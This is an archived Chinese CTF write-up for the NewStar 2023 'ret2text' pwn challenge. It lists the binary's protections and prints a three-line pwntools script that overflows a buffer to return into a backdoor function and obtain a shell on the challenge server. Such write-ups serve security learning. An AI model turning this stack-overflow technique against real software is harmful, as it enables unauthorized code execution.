---
title: newstar2023 week1 - ret2text
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/25/W1_ret2text
published_at: '2023-09-25'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:c86ad455e6e8609c8f44e17007f5397df0f6266a4f46a188fadb098fe3b292c7
---

> **原文标题**：newstar2023 week1 - ret2text
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/25/W1_ret2text>
> **发布日期**：2023-09-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`ret2text`, NX on, PIE off, Canary off, RELRO full
ghidra分析为64位程序

## 解题思路

`backdoor`函数直接打开sh了，打就完了

## EXPLOIT

```iseeu
from pwn import *
sh = remote("node4.buuoj.cn", 29533)
sh.sendline(b'0'*0x28 + p64(0x004011fb)) # addr of backdoor
sh.interactive()
```

Done.
